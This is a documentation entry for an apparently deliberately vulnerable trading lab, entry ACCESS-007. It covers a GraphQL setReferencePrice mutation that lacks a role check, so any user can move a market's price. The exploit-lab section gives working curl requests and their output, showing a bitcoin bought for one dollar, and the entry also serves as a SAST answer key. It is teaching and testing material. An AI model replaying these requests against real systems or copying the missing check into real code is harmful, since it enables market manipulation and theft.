<a id="access-007"></a>
# ACCESS-007 — `setReferencePrice`: a user moves a market

*Part of [`ACCESS` — authorization](README.md).*

<a id="access-007-agent"></a>
## ACCESS-007 — agent reference

- **Source:** `apps/trading/src/markets/set-reference-price.resolver.ts`
- **Operation:** GraphQL `setReferencePrice(symbol: String!, price: Decimal!)`, a signed-in user.
- **Sink:** `@Args('price', { type: () => DecimalScalar }) price: string`: no role check, so any signed-in caller moves the price a market fills at.
- **Flow:** `args.price` → the market's reference price written → the next market order fills at the price the caller chose.
- **Counterparts:** `apps/trading/src/markets/tick-prices.resolver.ts` (`tickPrices`, `@Roles('ADMIN')`: the price moves only by an administrator's tick), `apps/trading/src/internal/internal.controller.ts` (`POST /internal/admin/prices/tick`: behind the roles guard).
- **Tests:** `apps/trading/test/scenarios/access.int-spec.ts`.
- **Expected finding:** CWE-862, SAST, on `apps/trading/src/markets/set-reference-price.resolver.ts`. A SAST tool must report an administrator's operation reached with no role check. A report on the protected counterparts for this CWE is a false positive.

<a id="access-007-student"></a>
## ACCESS-007 — student guide

The reference price is what a market order fills at. Moving it is an administrator's operation: whoever can set it decides what every buyer pays. `setReferencePrice` checks that a token is present and no more, so a user sets the price and then trades at it.

The line (`apps/trading/src/markets/set-reference-price.resolver.ts`):

```ts
// ACCESS-007 / CWE-862: no role check; any signed-in caller moves the price a market fills at
@Args('price', { type: () => DecimalScalar }) price: string,
```

<a id="access-007-exploit"></a>
## ACCESS-007 — exploit lab

Run on 2026-11-28 against the whole lab, started by `pnpm start` on the port set 4600, 4601 to 4603, 4611, 4612, after a reset. `$URL` is trading's relay (`3202` on the defaults); `$A` is Alice's token. `acc007.json` holds the variables `{"symbol": "BTC-USD", "price": "1.00"}`; `acc007buy.json` a market buy of 1 BTC.

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" -d @acc007.json
# {"symbol": "BTC-USD", "price": "1.00"}
{"data":{"setReferencePrice":{"symbol":"BTC-USD","referencePrice":"1.00"}}}

$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" -d @acc007buy.json
# a market buy of 1 BTC, which fills at the reference price
{"data":{"placeOrder":{"id":"11","status":"FILLED","limitPrice":"1.00"}}}

$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" \
    -d '{"query":"{ wallet { asset balance } }"}' | jq -c '.data.wallet[] | select(.asset == "BTC" or .asset == "USD")'
{"asset":"BTC","balance":"1.00000000"}
{"asset":"USD","balance":"9999.00"}
```

One whole bitcoin for one dollar: the price a market fills at moved on a user's token, and the buy that followed it paid the price Alice chose.

<a id="access-007-safe"></a>
## ACCESS-007 — vulnerable and protected

| | Operation | What it does with the same price, on a user's token |
| --- | --- | --- |
| Vulnerable | `setReferencePrice(symbol, price)` | Writes the price the caller names: the market now fills at 1.00 |
| Counterpart 1 | `tickPrices` | `@Roles('ADMIN')`: a user's token is refused by the roles guard, `FORBIDDEN`, `This operation needs one of the roles ADMIN` |
| Counterpart 2 | `POST /internal/admin/prices/tick` | Behind the same guard: HTTP `403` |

**Scoped claim.** Each counterpart defeats this flaw for identical input: the request that moves BTC-USD to a dollar on Alice's token through `setReferencePrice` is refused by the roles guard before either counterpart runs. The claim is not that an administrator's tick cannot move a market, which is its purpose; only that a user's token moves none through them.

<a id="access-007-tests"></a>
## ACCESS-007 — tests

`apps/trading/test/scenarios/access.int-spec.ts`, describe `ACCESS-007 — setReferencePrice: a user moves a market`. One payload, sent to the vulnerable operation and to each protected counterpart:

- **The exploit:** Alice sets BTC-USD to a dollar, then buys a bitcoin for a dollar.
- **Counterpart 1:** the GraphQL counterpart refuses a user: `FORBIDDEN`, needs `ADMIN`.
- **Counterpart 2:** the REST counterpart refuses a user: 403, the roles guard.

The collection `postman/trading/vuln-nestjs.trading.postman_collection.json` carries the request `ACCESS-007 setReferencePrice moves a market, then a bitcoin costs a dollar`.
